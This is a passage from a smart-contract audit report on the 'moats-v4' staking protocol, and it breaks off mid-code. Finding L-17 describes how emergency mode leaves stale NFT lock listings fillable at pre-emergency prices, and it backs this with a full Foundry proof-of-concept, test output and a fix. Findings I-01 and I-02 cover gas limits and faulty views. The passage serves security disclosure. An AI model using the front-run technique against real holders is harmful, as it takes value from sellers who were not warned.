pays, and what moves is the lock discount: up to 95% of the principal for a long lock. The waiver itself is right. What is
missing is the announcement: discounted listings stay open and look unchanged to sellers, buyers and marketplaces, so
whoever notices the emergency first captures the difference.

This is not ordinary market risk. The value change is made by the protocol's own transaction, not by the market, and
the docs expect locks to trade on marketplaces: `docs/AUDIT.md` covers "Lock rewards earned while a Lockup NFT sits in
a marketplace escrow", and R-13 fixed metadata "shown on marketplaces". The protocol already announces the other change
of a lock's status, its end, with `MetadataUpdate` (case 4). The emergency is the only change it does not announce,
and the push the README prescribes, the only step that ends a listing, skips every contract holder.

This is not among the documented cases: `docs/AUDIT.md` (Known and accepted) lists only the front-run of an instant
`distributeReward()`, and R-09 covered only the reward remainder.

## Location of Affected Code

`enterEmergency()` waives every penalty; R-09 addressed only the reward remainder:

File: [src/MoatV4Admin.sol#L305-L309](https://github.com/0xminerminer/moats-v4/blob/339c158a53d8e9be954fca0d9809aa4194871e85/src/MoatV4Admin.sol#L305-L309)

```solidity
/// Owner, one-way. Stops deposits, waives every fee and penalty, and ends every stream.
/// R-09: the unstreamed remainder is NOT paid out. Paying it to current points let anyone who saw
/// this transaction coming stake just before it and leave fee-free with most of the remainder.
/// Nobody has earned it yet, so it becomes recoverable surplus for the owner to return to funders.
function enterEmergency() external viaMoat nonReentrant onlyOwner {
```

`exitLock()`: in an emergency any lock exits before its end, with no fee:

File: [src/MoatV4.sol#L267-L279](https://github.com/0xminerminer/moats-v4/blob/339c158a53d8e9be954fca0d9809aa4194871e85/src/MoatV4.sol#L267-L279)

```solidity
function exitLock(uint256 id) external nonReentrant {
    // code
    if (block.timestamp < p.end && !emergency) revert LockActive();
    _updateGlobal();
    uint256 fee = emergency ? 0 : _fee(p.amount);
    // code
}
```

The metadata's status depends on the end time only:

File: [src/PositionRenderer.sol#L42](https://github.com/0xminerminer/moats-v4/blob/339c158a53d8e9be954fca0d9809aa4194871e85/src/PositionRenderer.sol#L42)

```solidity
v.ended = block.timestamp >= v.end;
```

The protocol refreshes marketplaces when a lock reaches its end:

File: [src/MoatBase.sol#L693-L700](https://github.com/0xminerminer/moats-v4/blob/339c158a53d8e9be954fca0d9809aa4194871e85/src/MoatBase.sol#L693-L700)

```solidity
if (g.crossing) {
    // code
    _lockNFT().metadataUpdated(id);
}
```

Lockup NFT transfers stay open around the emergency (only rewards are settled):

File: [src/MoatLockNFT.sol#L73-L81](https://github.com/0xminerminer/moats-v4/blob/339c158a53d8e9be954fca0d9809aa4194871e85/src/MoatLockNFT.sol#L73-L81)

```solidity
function _update(address to, uint256 id, address auth) internal override returns (address) {
    address from = _ownerOf(id);
    if (from != address(0) && to != address(0) && msg.sender != address(moat)) {
        // Only attachLock puts a lock into the Moat; a plain transfer there would strand it.
        if (to == address(moat)) revert NotAuthorized();
        moat.onLockTransfer(id, from);
    }
    return super._update(to, id, auth);
}
```

## Impact

- **Stale listings are filled at the old price.** A 730-day lock listed at 600 on day 30 is bought after the
  emergency on day 40 and redeemed for 1,000: the buyer gains 400, the seller receives 600. Had anyone pushed the lock
  first, the seller would have received 1,000.
- **Nothing warns the seller or the marketplace.** The lock's metadata is byte-for-byte the same before and after the
  emergency, and no refresh event is emitted.
- **The push does not end contract-held listings.** A smart-contract wallet's listing is filled a day after the push
  (case 7), and an escrow or NFT AMM pool holding a lock keeps selling it at 600 (case 9): each time the buyer redeems
  1,000 and the seller receives 600.
- **The push takes blocks.** Pushing costs about 103,000 gas per lock, so one 10M-gas block reaches about 97 locks;
  listings of the locks not yet reached stay fillable meanwhile.
- **Pending-window purchases pay the same.** Buying ahead of the Safe's transaction also yields +400 per lock.
- **Every unexpired lock carries it.** The jump at the emergency is 948.86, 944.98 and 919.70 per 1,000 for locks
  with about 700, 180 and 30 days left; an expired lock gains only the 0.5% fee.
- **The foreknowledge R-09 closed for rewards still pays through locks.** Staking 99.6% of the points just before the
  emergency gains nothing of the 5,000 remainder.
- Principal in the Moat is not affected; the loss falls on holders whose locks are sold around the emergency.

## Proof of Concept

Complete PoC file: `test/findings/L17_EmergencyLockMarketFrontRun.t.sol`. It runs on the production route
(`ProtocolDeploy` and `MoatFactoryV4.deployMoat()`, the Safe as owner, the production renderer) and models a
non-custodial marketplace (`MockMarket`: the seller approves the market and posts a listing; anyone fills it later),
as Seaport and Blur work, a custodial sale contract (`EscrowPool`: it holds the lock and sells it at a set price, as
an escrow listing or an NFT AMM pair such as sudoswap's does) and a smart-contract wallet holder (`SmartWallet`;
Seaport accepts listings signed by contract wallets through ERC-1271). Each case is compared with a
control.

```solidity
// SPDX-License-Identifier: MIT
pragma solidity 0.8.24;

import "forge-std/Test.sol";
import {IERC20} from "@openzeppelin/contracts/token/ERC20/IERC20.sol";
import {IERC721} from "@openzeppelin/contracts/token/ERC721/IERC721.sol";
import {MoatV4} from "../../src/MoatV4.sol";
import {MoatV4Admin} from "../../src/MoatV4Admin.sol";
import {MoatLockNFT} from "../../src/MoatLockNFT.sol";
import {MoatFactoryV4} from "../../src/factory/MoatFactoryV4.sol";
import {ProtocolDeploy} from "../../script/ProtocolDeploy.sol";
import {MockERC20} from "../utils/Mocks.sol";
import {IERC4906} from "@openzeppelin/contracts/interfaces/IERC4906.sol";

/// A non-custodial NFT marketplace (the Seaport / Blur model): the seller approves the market once and posts a
/// listing; anyone fills it later, and the market moves the NFT from the seller's wallet.
contract MockMarket {
    struct Listing {
        address seller;
        uint256 price;
    }

    IERC20 public immutable cash;
    mapping(address => mapping(uint256 => Listing)) public listings;

    constructor(IERC20 c) {
        cash = c;
    }

    function list(address nft, uint256 id, uint256 price) external {
        require(IERC721(nft).ownerOf(id) == msg.sender, "not owner");
        listings[nft][id] = Listing(msg.sender, price);
    }

    function buy(address nft, uint256 id) external {
        Listing memory l = listings[nft][id];
        require(l.seller != address(0), "no listing");
        delete listings[nft][id];
        cash.transferFrom(msg.sender, l.seller, l.price);
        IERC721(nft).transferFrom(l.seller, msg.sender, id);
    }
}

/// A custodial sale contract (an escrow listing or an NFT AMM pool): the seller deposits the lock and the contract
/// sells it to anyone at its set price, paying the seller. The lock's holder is then the contract itself.
contract EscrowPool {
    IERC20 public immutable cash;
    address public immutable nft;
    address public immutable owner;
    uint256 public price;

    constructor(IERC20 c, address n, address o, uint256 p) {
        (cash, nft, owner, price) = (c, n, o, p);
    }

    function buy(uint256 id) external {
        cash.transferFrom(msg.sender, owner, price);
        IERC721(nft).transferFrom(address(this), msg.sender, id);
    }
}

/// A smart-contract wallet (a Safe or smart account) holding a lock: it can receive NFTs.
contract SmartWallet {
    function onERC721Received(address, address, uint256, bytes calldata) external pure returns (bytes4) {
        return this.onERC721Received.selector;
    }
}

/// [L-17] `enterEmergency` waives every early-exit penalty, so from that transaction on an unexpired lock is worth
/// its full principal. Lockup NFTs stay transferable, the Lockup NFT metadata keeps showing "Locked, N days left" and
/// no metadata-refresh event is emitted, so listings posted before the emergency stay fillable at their old price
/// until someone pushes the lock. Whoever fills them, or buys before the Safe's transaction executes, redeems the
/// full principal with `exitLock`. R-09 removed the same foreknowledge gain for the unstreamed reward remainder.
contract L17_EmergencyLockMarketFrontRunTest is Test {
    uint256 constant T0 = 1_000 days; // a day boundary
    uint256 constant LOCKED = 1_000e18;

    ProtocolDeploy.Protocol p;
    MockERC20 token;
    MockERC20 cash; // what buyers pay with
    MockERC20 reward;
    MoatV4 m;
    MoatLockNFT nft;
    MockMarket market;
    MoatFactoryV4.Deployment d;

    address safe = makeAddr("safe");
    address project = makeAddr("projectWallet");
    address seller = makeAddr("seller"); // lists or sells a lock
    address holder = makeAddr("holderControl"); // same lock, never sells
    address buyer = makeAddr("buyer");
    address pusher = makeAddr("anyonePushing");

    function setUp() public {
        vm.warp(T0);
        p = ProtocolDeploy.deploy(safe, safe);
        token = new MockERC20("Project", "PRJ", 18);
        cash = new MockERC20("Cash", "USD", 18);
        reward = new MockERC20("Reward", "RWD", 18);
        MoatFactoryV4.Params memory prm;
        prm.stakingToken = address(token);
        prm.rewardTokens = new address[](1);
        prm.rewardTokens[0] = address(reward);
        vm.prank(project);
        d = p.factory.deployMoat(prm);
        m = MoatV4(d.moat);
        nft = MoatLockNFT(d.lockNFT);
        market = new MockMarket(cash);
        address[2] memory us = [seller, holder];
        for (uint256 i; i < 2; ++i) {
            token.mint(us[i], 10_000e18);
            vm.startPrank(us[i]);
            token.approve(d.moat, type(uint256).max);
            m.lock(LOCKED, 730 days); // ids 1 (seller) and 2 (holder)
            vm.stopPrank();
        }
        cash.mint(buyer, 1_000_000e18);
        vm.prank(buyer);
        cash.approve(address(market), type(uint256).max);
    }

    /// The seller's own best exit right now: what an early exit would pay.
    function _floor(uint256 id) internal view returns (uint256) {
        (uint256 burnPart, uint256 protocolPart, uint256 fee) = m.previewEarlyExit(id);
        return LOCKED - burnPart - protocolPart - fee;
    }

    function _list(uint256 id, uint256 price) internal {
        vm.startPrank(seller);
        nft.setApprovalForAll(address(market), true);
        market.list(address(nft), id, price);
        vm.stopPrank();
    }

    function _redeem(address who, uint256 id) internal returns (uint256 got) {
        uint256 b0 = token.balanceOf(who);
        vm.prank(who);
        m.exitLock(id);
        got = token.balanceOf(who) - b0;
    }

    /// Enters emergency and returns how many events the Lockup NFT emitted in that transaction.
    function _enterEmergency() internal returns (uint256 nftEvents) {
        vm.recordLogs();
        vm.prank(safe);
        MoatV4Admin(d.moat).enterEmergency();
        Vm.Log[] memory logs = vm.getRecordedLogs();
        for (uint256 i; i < logs.length; ++i) {
            if (logs[i].emitter == address(nft)) ++nftEvents;
        }
    }

    /// 1. No foreknowledge needed. The seller lists a 730-day lock at 600 on day 30, before anyone plans an emergency.
    ///    The Safe enters emergency on day 40. The metadata does not change and no refresh event is emitted, so the
    ///    listing still shows a lock with ~690 days left. A buyer fills it in the next block and redeems 1,000.
    ///    Control: had anyone pushed the lock first, the listing could not be filled and the seller would get 1,000.
    function test_1_ListingPostedBeforeTheEmergencyIsFilledAfterIt() public {
        vm.warp(T0 + 30 days);
        _list(1, 600e18);
        vm.warp(T0 + 40 days);

        string memory uriBefore = nft.tokenURI(1);
        uint256 nftEvents = _enterEmergency();
        assertEq(nftEvents, 0, "no MetadataUpdate / BatchMetadataUpdate at the emergency");
        assertEq(keccak256(bytes(nft.tokenURI(1))), keccak256(bytes(uriBefore)), "metadata unchanged: still Locked");
        uint256 s0 = vm.snapshotState();

        // Control: someone pushes the lock first (the README's emergency procedure). The listing is dead.
        vm.prank(pusher);
        MoatV4Admin(d.moat).emergencyReturnLocks(_one(1));
        assertEq(token.balanceOf(seller), 10_000e18, "control: the seller receives the full 1,000");
        vm.prank(buyer);
        vm.expectRevert();
        market.buy(address(nft), 1);
        vm.revertToState(s0);

        // The buyer is first: fills the old listing in the next block.
        vm.warp(block.timestamp + 12);
        vm.prank(buyer);
        market.buy(address(nft), 1);
        uint256 got = _redeem(buyer, 1);
        emit log_named_decimal_uint("listing price paid", 600e18, 18);
        emit log_named_decimal_uint("buyer redeems", got, 18);
        emit log_named_decimal_uint("seller receives", cash.balanceOf(seller), 18);
        emit log_named_decimal_uint("control holder redeems", _redeem(holder, 2), 18);
        assertEq(got, LOCKED, "full principal, fee-free");
        assertEq(cash.balanceOf(seller), 600e18, "the seller is paid the pre-emergency price");
    }

    /// 2. The pending window. The Safe's transaction is public while signatures are collected and in the mempool;
    ///    a buyer who sees it fills listings first, in an earlier block or ahead of it in the same block.
    function test_2_BuyingBeforeThePendingEmergencyExecutes() public {
        vm.warp(T0 + 30 days);
        uint256 floor = _floor(1);
        _list(1, 600e18);
        vm.prank(buyer);
        market.buy(address(nft), 1); // ahead of the Safe's transaction
        _enterEmergency();
        uint256 got = _redeem(buyer, 1);
        emit log_named_decimal_uint("seller's early-exit value before the emergency", floor, 18);
        emit log_named_decimal_uint("buyer redeems", got, 18);
        assertLt(floor, 600e18, "the sale was above the seller's own exit value");
        assertEq(got - 600e18, 400e18, "buyer +400 per lock");
    }

    /// 3. Every unexpired lock carries the jump: ~700, ~180 and ~30 days left.
    function test_3_ValueJumpForEveryUnexpiredLock() public {
        vm.startPrank(seller);
        uint256 id180 = m.lock(LOCKED, 181 days);
        uint256 id30 = m.lock(LOCKED, 31 days);
        vm.stopPrank();
        vm.warp(T0 + 1 days);
        uint256[3] memory ids = [uint256(1), id180, id30];
        uint256[3] memory floors;
        for (uint256 i; i < 3; ++i) {
            floors[i] = _floor(ids[i]);
        }
        _enterEmergency();
        for (uint256 i; i < 3; ++i) {
            uint256 got = _redeem(seller, ids[i]);
            assertEq(got, LOCKED, "every lock redeems at principal");
            emit log_named_decimal_uint("value jump at enterEmergency", got - floors[i], 18);
        }
    }

    /// 4. Control: the protocol does refresh marketplaces when a lock's status changes at its end
    ///    (`metadataUpdated`, MoatBase.sol:699). It does not at the emergency (case 1).
    function test_4_Control_LockEndRefreshesMetadata() public {
        vm.prank(seller);
        uint256 id = m.lock(LOCKED, 31 days);
        string memory uriLocked = nft.tokenURI(id);
        vm.warp(T0 + 33 days);
        assertTrue(keccak256(bytes(nft.tokenURI(id))) != keccak256(bytes(uriLocked)), "status changed at the end");
        vm.expectEmit(address(nft));
        emit IERC4906.MetadataUpdate(id);
        vm.prank(seller);
        m.claim(new address[](0), _one(id)); // the first settlement after the end
    }

    /// 5. Control (R-09): the same foreknowledge through staking gains nothing of the reward remainder.
    function test_5_Control_StakingBeforeEmergencyGainsNothing() public {
        reward.mint(project, 10_000e18);
        vm.startPrank(project);
        reward.approve(d.moat, type(uint256).max);
        m.notifyReward(address(reward), 7_000e18, 7 days);
        vm.stopPrank();
        vm.warp(T0 + 2 days);
        token.mint(buyer, 1_000_000e18);
        vm.startPrank(buyer);
        token.approve(d.moat, type(uint256).max);
        m.stake(1_000_000e18); // 99.6% of the points, right before the emergency
        vm.stopPrank();
        _enterEmergency();
        address[] memory t = new address[](1);
        t[0] = address(reward);
        vm.prank(buyer);
        m.claim(t, new uint256[](0));
        assertEq(reward.balanceOf(buyer), 0, "staking front-run: 0 of the 5,000 remainder");
    }

    /// 6. Control: an expired lock has no discount; the emergency only waives its 0.5% fee.
    function test_6_Control_ExpiredLockOnlySavesTheFee() public {
        vm.warp(T0 + 732 days);
        assertEq(_redeem(holder, 2), 995e18, "normal mode: 0.5% fee");
        _enterEmergency();
        assertEq(_redeem(seller, 1), LOCKED, "emergency: +5 only");
    }

    /// 7. The push does not end the listing of a lock held by a smart-contract wallet (a Safe, a smart account): it
    ///    skips holders with code and no chosen recipient, so the listing stays fillable after the push for as long
    ///    as the holder does not act. Control: case 1, where the push ends an EOA's listing.
    function test_7_PushSkipsSmartWalletSoItsListingStaysFillable() public {
        vm.warp(T0 + 30 days);
        _list(1, 600e18);
        vm.etch(seller, address(new SmartWallet()).code); // the seller is a smart-contract wallet
        vm.warp(T0 + 40 days);
        _enterEmergency();
        vm.prank(pusher);
        MoatV4Admin(d.moat).emergencyReturnLocks(_one(1)); // the README's procedure: push locks first
        assertEq(nft.ownerOf(1), seller, "the push skipped the smart wallet's lock");
        vm.warp(block.timestamp + 1 days);
        vm.prank(buyer);
        market.buy(address(nft), 1);
        uint256 got = _redeem(buyer, 1);
        emit log_named_decimal_uint("a day after the push, buyer redeems", got, 18);
        emit log_named_decimal_uint("smart-wallet seller receives", cash.balanceOf(seller), 18);
        assertEq(got, LOCKED, "full principal");
        assertEq(cash.balanceOf(seller), 600e18, "the seller is paid the pre-emergency price");
    }

    /// 8. Pushing is bounded per block: 100 locks with a funded reward stream, pushed in one call. Locks beyond what
    ///    one block can push keep their listings fillable until a later block reaches them.
    function test_8_PushesPerBlock() public {
        reward.mint(project, 10_000e18);
        vm.startPrank(project);
        reward.approve(d.moat, type(uint256).max);
        m.notifyReward(address(reward), 10_000e18, 30 days);
        vm.stopPrank();
        uint256 n = 100;
        uint256[] memory ids = new uint256[](n);
        for (uint256 i; i < n; ++i) {
            address h = makeAddr(string.concat("lockHolder", vm.toString(i)));
            token.mint(h, LOCKED);
            vm.startPrank(h);
            token.approve(d.moat, type(uint256).max);
            ids[i] = m.lock(LOCKED, 365 days);
            vm.stopPrank();
        }
        vm.warp(T0 + 10 days);
        _enterEmergency();
        vm.prank(pusher);
        uint256 g0 = gasleft();
        MoatV4Admin(d.moat).emergencyReturnLocks(ids);
        uint256 per = (g0 - gasleft()) / n;
        emit log_named_uint("gas per lock pushed", per);
        emit log_named_uint("locks pushed per 10M-gas block", 10_000_000 / per);
        assertLt(10_000_000 / per, 1_000, "a 10M block pushes fewer than 1,000 locks");
    }

    /// 9. A lock deposited in a custodial sale contract (escrow listing, NFT AMM pool) before the emergency. The holder
    ///    is the contract, so the push always skips it, and the contract keeps selling at its set price with nobody
    ///    to cancel in time. A buyer a day after the push redeems 1,000 for 600.
    function test_9_EscrowOrPoolKeepsSellingAfterThePush() public {
        vm.warp(T0 + 30 days);
        EscrowPool pool = new EscrowPool(cash, address(nft), seller, 600e18);
        vm.prank(seller);
        nft.transferFrom(seller, address(pool), 1); // deposited for sale
        vm.warp(T0 + 40 days);
        _enterEmergency();
        vm.prank(pusher);
        MoatV4Admin(d.moat).emergencyReturnLocks(_one(1));
        assertEq(nft.ownerOf(1), address(pool), "the push skipped the pool's lock");
        vm.warp(block.timestamp + 1 days);
        vm.prank(buyer);
        cash.approve(address(pool), type(uint256).max);
        vm.prank(buyer);
        pool.buy(1);
        uint256 got = _redeem(buyer, 1);
        emit log_named_decimal_uint("pool sale, buyer redeems", got, 18);
        emit log_named_decimal_uint("pool sale, seller receives", cash.balanceOf(seller), 18);
        assertEq(got, LOCKED);
        assertEq(cash.balanceOf(seller), 600e18);
    }

    function _one(uint256 id) internal pure returns (uint256[] memory a) {
        a = new uint256[](1);
        a[0] = id;
    }
}
```

Run:

```sh
forge test --match-path test/findings/L17_EmergencyLockMarketFrontRun.t.sol -vv
```

Result (9/9 pass on both the `shanghai` and `paris` builds):

```
[PASS] test_1_ListingPostedBeforeTheEmergencyIsFilledAfterIt()
  listing price paid: 600.000000000000000000
  buyer redeems: 1000.000000000000000000
  seller receives: 600.000000000000000000
  control holder redeems: 1000.000000000000000000
[PASS] test_2_BuyingBeforeThePendingEmergencyExecutes()
  seller's early-exit value before the emergency: 88.654500000000000000
  buyer redeems: 1000.000000000000000000
[PASS] test_3_ValueJumpForEveryUnexpiredLock()
  value jump at enterEmergency: 948.857000000000000000
  value jump at enterEmergency: 944.976500000000000000
  value jump at enterEmergency: 919.703500000000000000
[PASS] test_4_Control_LockEndRefreshesMetadata()
[PASS] test_5_Control_StakingBeforeEmergencyGainsNothing()
[PASS] test_6_Control_ExpiredLockOnlySavesTheFee()
[PASS] test_7_PushSkipsSmartWalletSoItsListingStaysFillable()
  a day after the push, buyer redeems: 1000.000000000000000000
  smart-wallet seller receives: 600.000000000000000000
[PASS] test_8_PushesPerBlock()
  gas per lock pushed: 102977
  locks pushed per 10M-gas block: 97
[PASS] test_9_EscrowOrPoolKeepsSellingAfterThePush()
  pool sale, buyer redeems: 1000.000000000000000000
  pool sale, seller receives: 600.000000000000000000
Suite result: ok. 9 passed; 0 failed; 0 skipped
```

| Test                                                      | Setup                                                                                 | Result                                                                                                                                                                                              |
| --------------------------------------------------------- | ------------------------------------------------------------------------------------- | --------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------- |
| `test_1_ListingPostedBeforeTheEmergencyIsFilledAfterIt()` | a 730-day lock listed at 600 on day 30; emergency on day 40; filled in the next block | metadata identical before and after, no refresh event; the buyer redeems 1,000, the seller receives 600. Control: the lock pushed first, the listing cannot be filled and the seller receives 1,000 |
| `test_2_BuyingBeforeThePendingEmergencyExecutes()`        | a listing filled ahead of the Safe's transaction                                      | the seller's early-exit value was 88.65; the buyer redeems 1,000 (+400)                                                                                                                             |
| `test_3_ValueJumpForEveryUnexpiredLock()`                 | locks with about 700, 180 and 30 days left                                            | value jump at the emergency: 948.86, 944.98 and 919.70 per 1,000                                                                                                                                    |
| `test_4_Control_LockEndRefreshesMetadata()`               | a 31-day lock reaches its end                                                         | the metadata changes and `MetadataUpdate` is emitted at the first settlement                                                                                                                        |
| `test_5_Control_StakingBeforeEmergencyGainsNothing()`     | 1,000,000 staked just before the emergency during a 7,000 stream                      | 0 of the 5,000 remainder (R-09)                                                                                                                                                                     |
| `test_6_Control_ExpiredLockOnlySavesTheFee()`             | an expired lock                                                                       | normal exit 995, emergency exit 1,000: +5 only                                                                                                                                                      |
| `test_7_PushSkipsSmartWalletSoItsListingStaysFillable()`  | case 1 with a smart-contract wallet as seller; the lock is pushed after the emergency | the push skips it; a day later the buyer fills the listing and redeems 1,000, the seller receives 600                                                                                               |
| `test_8_PushesPerBlock()`                                 | 100 locks with a funded stream, pushed in one call                                    | 102,977 gas per lock: 97 locks per 10M-gas block                                                                                                                                                    |
| `test_9_EscrowOrPoolKeepsSellingAfterThePush()`           | the lock deposited in a sale contract at 600 before the emergency; pushed after it    | the push skips the pool; a day later the buyer pays 600 and redeems 1,000                                                                                                                           |

## Recommendation

Show the emergency to the market in the same transaction: render every lock as redeemable and tell marketplaces to
refresh all Lockup NFTs, as the protocol already does for a single lock at its end:

```diff
 // src/interfaces/IMoatReceipts.sol (ILockNFT)
     function metadataUpdated(uint256 id) external;
+    function allMetadataUpdated() external;
```

```diff
 // src/MoatLockNFT.sol
     function metadataUpdated(uint256 id) external onlyMoat {
         emit MetadataUpdate(id);
     }
+
+    /// Every lock's metadata changed at once (the Moat entered emergency).
+    function allMetadataUpdated() external onlyMoat {
+        emit BatchMetadataUpdate(0, type(uint256).max);
+    }
```

```diff
 // src/MoatV4Admin.sol, enterEmergency
+        _lockNFT().allMetadataUpdated(); // every lock is now redeemable at principal: marketplaces refresh
         emit EmergencyEntered(block.timestamp);
```

```diff
 // src/PositionRenderer.sol, _view
-        v.ended = block.timestamp >= v.end;
+        v.ended = block.timestamp >= v.end || moat.emergency(); // in emergency every lock exits now, at principal
```

In an emergency every lock then shows "Unlocked" (1.00x, 0 days left), and marketplaces receive the refresh in the
emergency transaction itself, so sellers and buyers see what a listed lock is now worth. A listing stays fillable
until its seller cancels it or the lock is pushed, and a lock held by a contract (cases 7 and 9) is never pushed, so
for those the refreshed metadata is what prompts the owner to cancel or withdraw. The Safe should push unexpired locks
right after the emergency, as the README's procedure already orders (`emergencyReturnLocks()` first), and collect signatures for `enterEmergency()`
without publishing the transaction as pending, submitting it through a private relay on chains with a public mempool.
The waiver itself stays: it is what lets every holder out at once. The admin extension grows by 91 bytes (23,368 on
`shanghai`, 23,797 on `paris`). With the fix, case 1 fails as intended (the emergency now emits the refresh); cases 7 to 9
still pass, as they measure listings the fix announces but cannot cancel. No test in the team's suite fails.

## Team Response

Fixed, the emergency mode was removed.

# [I-01] `deployMoat()` Launch Configurations Can Exceed the 10M-Gas Block

## Severity

Informational Risk

## Description

`deployMoat()` deploys the Moat, its receipt tokens, the NFT boost module, and all launch configuration in one transaction. The base deployment uses about 8.0M gas. Each launch reward token adds about 101k gas because the factory calls `addRewardToken()`, which initializes the token's reward record, list entry, and first segment.

The protocol supports up to 25 reward tokens and targets Helicon chains with a 10M-gas block at the default rate. A deployment with 21 launch reward tokens already exceeds that limit. The maximum configuration of 25 launch reward tokens uses about 10.43M gas. A sufficiently long metadata URI can make a smaller launch configuration exceed the same limit.

The deployment can still succeed by launching with fewer reward tokens and adding the remaining tokens afterward. However, neither the factory nor the deployment workflow prevents an undeployable launch configuration, and the README states only that deploying a Moat costs about 8M gas.

## Location of Affected Code

`deployMoat()` configures every launch reward token in the deployment transaction:

File: [src/factory/MoatFactoryV4.sol#L139-L151](https://github.com/0xminerminer/moats-v4/blob/339c158a53d8e9be954fca0d9809aa4194871e85/src/factory/MoatFactoryV4.sol#L139-L151)

```solidity
// Configure while the factory is a primary admin. The boost module is fixed for good here.
MoatV4Admin a = MoatV4Admin(d.moat);
a.setNftBoostModule(d.nftBoostModule);
for (uint256 i; i < p.rewardTokens.length; ++i) {
    a.addRewardToken(p.rewardTokens[i]);
}
MoatBase.Caps calldata c = p.caps;
if (c.maxStaked != 0 || c.maxLocked != 0 || c.maxBurned != 0 || c.maxTotal != 0) a.setCaps(c);
if (bytes(p.metadataURI).length != 0) a.setMetadataURI(p.metadataURI);
if (p.stakingOff || p.lockingOff || p.burningOff) a.setDeposits(!p.stakingOff, !p.lockingOff, !p.burningOff);
if (renderer != address(0)) MoatLockNFT(d.lockNFT).setRenderer(renderer);

a.renounceRole(MoatV4(d.moat).PRIMARY_ADMIN_ROLE()); // the factory keeps nothing
```

The repository permits 25 reward tokens while documenting an approximately 8M-gas deployment:

File: [src/MoatBase.sol#L65](https://github.com/0xminerminer/moats-v4/blob/339c158a53d8e9be954fca0d9809aa4194871e85/src/MoatBase.sol#L65)

```solidity
uint256 public constant MAX_REWARD_TOKENS = 25;
```

File: [README.md](https://github.com/0xminerminer/moats-v4/blob/339c158a53d8e9be954fca0d9809aa4194871e85/README.md)

- "Deploying a Moat costs ~8M gas" (L224)

## Impact

A deployment containing more than about 20 launch reward tokens cannot fit in a 10M-gas block. Safe migration deployments have the same limitation and include additional Safe overhead. The transaction reverts without losing funds, but operators must change the launch configuration and retry.

## Proof of Concept

Save the following file as `test/audit/I01_DeployGas.t.sol` and run:

```bash
forge test --match-path test/audit/I01_DeployGas.t.sol -vv
```

```solidity
// SPDX-License-Identifier: MIT
pragma solidity 0.8.24;

import "forge-std/Test.sol";
import {MoatFactoryV4} from "../../src/factory/MoatFactoryV4.sol";
import {ProtocolDeploy} from "../../script/ProtocolDeploy.sol";
import {MockERC20} from "../utils/Mocks.sol";

contract I01_DeployGasTest is Test {
    uint256 constant HELICON_BLOCK = 10_000_000;

    ProtocolDeploy.Protocol p;
    MockERC20 token;
    address safe = makeAddr("platformSafe");
    address project = makeAddr("projectDeployer");

    function setUp() public {
        vm.warp(1_000 days);
        p = ProtocolDeploy.deploy(safe, makeAddr("feeRecipient"));
        token = new MockERC20("Moat Token", "MOAT", 18);
    }

    function _deploy(uint256 nTokens, uint256 uriBytes) internal returns (uint256) {
        MoatFactoryV4.Params memory prm;
        prm.stakingToken = address(token);
        prm.rewardTokens = new address[](nTokens);
        for (uint256 i; i < nTokens; ++i) {
            prm.rewardTokens[i] = address(new MockERC20("R", "R", 18));
        }

        bytes memory uri = new bytes(uriBytes);
        for (uint256 i; i < uriBytes; ++i) {
            uri[i] = "a";
        }
        prm.metadataURI = string(uri);

        vm.prank(project);
        p.factory.deployMoat(prm);
        return vm.lastCallGas().gasTotalUsed;
    }

    function test_OneRewardTokenFits() public {
        uint256 gasUsed = _deploy(1, 0);
        emit log_named_uint("one launch reward token", gasUsed);
        assertLt(gasUsed, HELICON_BLOCK);
    }

    function test_TwentyRewardTokensFit() public {
        uint256 gasUsed = _deploy(20, 0);
        emit log_named_uint("twenty launch reward tokens", gasUsed);
        assertLt(gasUsed, HELICON_BLOCK);
    }

    function test_TwentyOneRewardTokensDoNotFit() public {
        uint256 gasUsed = _deploy(21, 0);
        emit log_named_uint("twenty-one launch reward tokens", gasUsed);
        assertGt(gasUsed, HELICON_BLOCK);
    }

    function test_MaxRewardTokensDoNotFit() public {
        uint256 gasUsed = _deploy(25, 0);
        emit log_named_uint("twenty-five launch reward tokens", gasUsed);
        assertGt(gasUsed, HELICON_BLOCK);
    }

    function test_FifteenTokensAndLongUriDoNotFit() public {
        uint256 gasUsed = _deploy(15, 1_000);
        emit log_named_uint("fifteen tokens and 1,000-byte URI", gasUsed);
        assertGt(gasUsed, HELICON_BLOCK);
    }
}
```

The measured results are:

```text
1 reward token:                         8,005,436 gas
20 reward tokens:                       9,923,210 gas
21 reward tokens:                      10,024,148 gas
25 reward tokens:                      10,427,900 gas
15 reward tokens and 1,000-byte URI:   10,179,441 gas
```

## Recommendation

Document the base deployment cost and the additional cost per launch reward token. Reject or warn about launch configurations estimated to exceed the target chain's block limit. Operators can deploy with fewer launch reward tokens and add the remaining tokens afterward.

## Team Response

Fixed.

# [I-02] Historical Accumulator Views Return Zero or Revert on Days Without Snapshots

## Severity

Informational Risk

## Description

`accAtDay(token, day)` and `accNftAtDay(token, day)` are exposed as reward-accounting views for applications and indexers. For a past day, both functions obtain the day's clocks through `_clockPreview()`, which reads `_clockAt[day]` through `_clockStored()`.

The protocol stores a clock snapshot only on a day when a lock or reward stream ends. An ordinary past day has no snapshot, so `_clockAt[day]` contains zero values. Passing those values into `_tokenAt()` can produce two incorrect behaviors:

- The function returns zero even though rewards had accrued by that day.
- If the relevant segment started after the global clock had advanced, `_segValue()` subtracts the segment's nonzero starting clock from zero and reverts with an arithmetic underflow.

The functions do not document that callers may query only event days. Claims and holder previews remain correct because their internal calls request clock values only for days that the protocol snapshots.

## Location of Affected Code

File: [src/MoatV4Admin.sol#L469-L472](https://github.com/0xminerminer/moats-v4/blob/339c158a53d8e9be954fca0d9809aa4194871e85/src/MoatV4Admin.sol#L469-L472)

```solidity
function accAtDay(address token, uint256 day) external view viaMoat returns (uint256 acc) {
    uint256 b = day * DAY;
    (acc,) = _tokenAt(token, b, _clockPreview(b, NEED_ALL), _clockPreview, false);
}
```

File: [src/MoatV4Admin.sol#L475-L478](https://github.com/0xminerminer/moats-v4/blob/339c158a53d8e9be954fca0d9809aa4194871e85/src/MoatV4Admin.sol#L475-L478)

```solidity
function accNftAtDay(address token, uint256 day) external view viaMoat returns (uint256 accNft) {
    uint256 b = day * DAY;
    (, accNft) = _tokenAt(token, b, _clockPreview(b, NEED_ALL), _clockPreview, true);
}
```

`_clockStored()` reads the snapshot for the requested day:

File: [src/MoatBase.sol#L441-L447](https://github.com/0xminerminer/moats-v4/blob/339c158a53d8e9be954fca0d9809aa4194871e85/src/MoatBase.sol#L441-L447)

```solidity
